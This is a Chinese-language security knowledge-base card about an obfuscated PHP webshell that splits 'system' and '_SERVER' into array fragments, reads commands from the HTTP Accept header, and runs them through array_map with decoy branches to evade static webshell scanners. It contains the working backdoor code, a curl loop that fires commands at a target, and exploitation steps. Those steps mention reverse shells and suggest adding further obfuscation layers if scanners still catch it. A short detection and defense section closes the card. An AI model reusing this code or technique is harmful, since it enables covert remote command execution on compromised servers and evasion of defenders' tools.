---
id: web-php-rce-array-column-implode-extract-array-map-webshell-bypass
title: PHP 免杀 WebShell：array_column+implode 拼装 system 与 _SERVER、变量变量取 Accept 头、extract+array_map 回调执行，恒假分支与随机元素作诱饵
type: scenario
domain: web
path: web/php/rce
technique: php-array-column-implode-extract-array-map-webshell
tags:
- php
- webshell
- rce
- av-bypass
- obfuscation
- array-map
- extract
- taint-analysis
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1151
  verified_at: '2026-12-13T11:50:30+08:00'
  notes: 已对照原文全文与 5 张图片核对；并对关键语义实测 PHP7.3：$$string2[HTTP_ACCEPT] 确等价于 $_SERVER[HTTP_ACCEPT]（卡片 ${$string2}[...] 表述与实测一致），parse_str 将 $a 改写为 array_map、array_column/implode 拼出 system/_SERVER、rand 1/3 命中命令元素、恒假严格比较等均复算成立；修正说明：文章代码块 $$string1 为笔误，卡片按截图 $$string2 采用正确形式
url: /docs/web/php/rce/web-php-rce-array-column-implode-extract-array-map-webshell-bypass/
draft: false
kb_aliases:
- array_column 拼接免杀马
- extract array_map 免杀 webshell
- 变量变量取 HTTP_ACCEPT 命令
- 复杂逻辑数组混淆 webshell
- 隐式数据流免杀 PHP 马
---

## 一句话结论

用 `array_column` 取出数组各列、`implode` 拼接出 `system` 函数名与 `_SERVER` 超全局变量名，`parse_str` 改写 `$a` 为 `array_map`，再用变量变量 `$$string2['HTTP_ACCEPT']` 取请求头、`extract` 导入命令串，最后 `array_map($a, array($array[rand(0,2)]))` 动态回调执行；命令从 `Accept` 头传入。全文件没有 `system($_GET)`、`eval($_POST)` 这类关键字组合，source（超全局）到 sink（命令执行）的数据流被拆成多段隐式传递，并混入恒假比较与随机元素等诱饵，用于规避基于关键字与污点跟踪的 webshell 静态查杀。

## 原理

- **检测模型**：主流 webshell 查杀（D盾/河马类）做两件事——把 `$_GET/$_POST/$_COOKIE/$_REQUEST/$_SERVER/$_FILES/$GLOBALS` 视为污点 source，把 `system/eval/assert/call_user_func` 等视为 sink，沿数据流跟踪；同时匹配 `eval($_POST[...])` 等固定结构特征。绕过思路就是切断 source 到 sink 的可跟踪路径并消除关键字字面量。
- **字符串拆解**：记录数组里把敏感字符串拆成碎片列：`last_name` 列为 `['sy','s','t','em']`，`implode` 得 `system`；`first_name` 列为 `['_','SER','VE','R']`，得 `_SERVER`；`id` 列为 `['array','_','ma','p']`，得 `array_map`。源码文件中不存在连续的 `system`、`_SERVER`、`array_map` 字面量，纯关键字/正则规则全部落空。
- **parse_str 改写变量**：`parse_str($a=implode(...), $aarryy)` 利用赋值表达式把 `$a` 覆盖为 `'array_map'`（后面作为回调名使用），同时把该字符串解析进 `$aarryy` 数组——后者是无关的诱饵变量，进一步干扰数据流图。
- **变量变量取请求头**：`$$string2['HTTP_ACCEPT']` 按 PHP 解析规则等价于 `${$string2}['HTTP_ACCEPT']`，即 `${'_SERVER'}['HTTP_ACCEPT']` = `$_SERVER['HTTP_ACCEPT']`。命令放入 `Accept` 请求头即可，避开常见的 GET/POST 参数 source 优先级。
- **extract 导入命令串**：命令先落在 `$c`，再 `$f=array("nhao"=>$c); extract($f)` 生成 `$nhao`——变量名与数据流在静态视角被重构一次；`array_push($array, $nhao)` 后命令串藏在数组下标 2。
- **动态回调执行**：`$a($array[0], array($array[rand(0,2)]))` 中 `$a='array_map'`、`$array[0]='system'`，即 `array_map('system', array(<随机元素>))`；随机元素从 `'system'`、`'_SERVER'`、`$nhao`（命令）三选一，只有选中 `$nhao` 时才真正执行命令（约 1/3 概率/请求）。`array_map` 既不是直接 sink 也能打断“函数名→参数”的直接调用特征。
- **触发门与诱饵**：`if(1===$_GET[1])` 用严格比较把字符串 GET 值与整数 1 比较，恒假，是无用分支；真正的门是 `intval($_GET[1])>1`（如 `?1=2` 进入 extract 分支）。末尾 `if("a"===$a(...))` 的严格比较也恒假，`echo 1` 永不执行，纯属诱饵。这些分支专门拖慢/污染 fuzz 与符号执行类分析器（对应原文引用的 SpeedBump/BranchTrap/AntiHybrid 思路：隐式数据流 + 敏感分支污染覆盖率）。
- **为什么整体有效**：敏感字符串无字面量、sink 经动态变量间接调用、source 是优先级较低的 `$_SERVER` 头、命令变量经 `extract` 改名、执行概率化——关键字引擎与浅层污点分析都容易漏报或降级；但语义上仍是完整的一条 `Header → system` 命令执行链。

## 触发条件

- webshell 文件已落地且可通过 Web 访问（上传/写入/包含等前置漏洞）。
- PHP ≥ 5.5（`array_column` 依赖），PHP 7/8 均可（本链未用 `assert` 字符串求值，不受 `zend.assertions` 限制）。
- 请求需带 `?1=2` 之类使 `intval($_GET[1])>1` 成立的参数，并通过 `Accept` 头传入命令。
- 静态防护以关键字/浅层污点分析为主，人工审计或动态检测缺位。

## 利用步骤

1. 上传/写入该 webshell（结构：碎片数组 + array_column/implode 拼接 + parse_str/extract + array_map 动态回调）。
2. 构造请求：GET 参数 `1=2`，HTTP 头 `Accept: <命令>`。
3. 由于随机元素（`rand(0,2)`），单次请求不一定命中命令分支，重复发送直至命令被执行，观察响应回显（截图中 `Accept: ping` 触发了 ping 的输出）。
4. 成功后可在头中执行任意命令（读文件、写 webshell、反弹 shell 等）。
5. 若目标扫描器仍能识别，可继续加层（多拆一层变量、换其他超全局头名、改回调名来源等）。

## PoC

最小触发请求（shell 中 `system` 的输出直接回显在响应里）：

```bash
# 重复执行，直到 rand 命中命令分支（约 1/3 概率）
for i in $(seq 1 10); do
  curl -s -H 'Accept: id' 'http://target/upload/shell.php?1=2' && break
done
```

对应核心代码（文章样本，逐行解释见原理）：

```php
parse_str($a = implode('', array_column($records, 'id')), $aarryy); // $a='array_map'，$aarryy 为诱饵
$string1 = implode('', array_column($records, 'last_name'));  // "system"
$string2 = implode('', array_column($records, 'first_name')); // "_SERVER"
$array = array();
array_push($array, $string1, $string2);
if (intval($_GET[1]) > 1) {
    $c = $$string2['HTTP_ACCEPT'];   // $_SERVER['HTTP_ACCEPT']
    extract(array("nhao" => $c));    // $nhao = 命令
}
array_push($array, $nhao);
$a($array[0], array($array[rand(0, 2)]));  // array_map('system', [随机元素])
```

注：`?1=2` 使门成立；`Accept` 头的值即待执行命令；`rand(0,2)` 选中 `$nhao` 时执行。

## 变体与关联

- 同源回调思路：`web-php-rce-class-array-map-assert-webshell`（类封装 + `array_map(assert, $_POST)`）——同为“回调函数执行”，但 source 是 POST、sink 是 assert、无字符串拆解与 extract；本卡是 system + Accept 头 + 拼字符串 + extract 变体。
- 拼函数名类：`web-php-rce-chr-concat-variable-function-blacklist-bypass`（chr 拼接 + 变量函数）、`web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass`（异或拼接）——本卡改用 `array_column/implode` 从数组列拼接，视觉上更“业务化”。
- 隐式数据流对抗原理：原文引用的 AntiHybrid（把显式数据流转成隐式）、SpeedBump（错误路径注入延迟）、BranchTrap（敏感分支污染覆盖率），与恒假比较、随机元素、诱饵解析变量一一对应。
- `web-php-rce-filter-input-filter-callback-webshell` 等回调类卡可对照。

## 检测与防御

- **静态检测**：对 `array_column`/`implode` 拼出的字符串做常量折叠与还原；把 `$$var['HTTP_*']`、`extract(array(...))`、`array_map($动态变量, ...)`、`rand()` 参与 sink 参数等列为高危组合；不要只匹配 `system(`、`eval(` 字面量。
- **动态/RASP**：RASP 或 php-fpm 层的函数调用钩子能直接看到 `system` 被 array_map 调用，不依赖数据流还原；同时监控 header 中出现命令形态（ping、whoami、curl 等）。
- **防御**：`disable_functions` 禁用 system/exec/shell_exec 等命令函数；上传目录禁止执行 PHP；WAF 检查所有请求头（不只 GET/POST）；代码审计结合人工还原字符串；开启 open_basedir 限制影响面。
- **注意**：PHP 8 下本链仍然有效（未依赖 assert 字符串执行），不能仅靠版本推断“无害”。
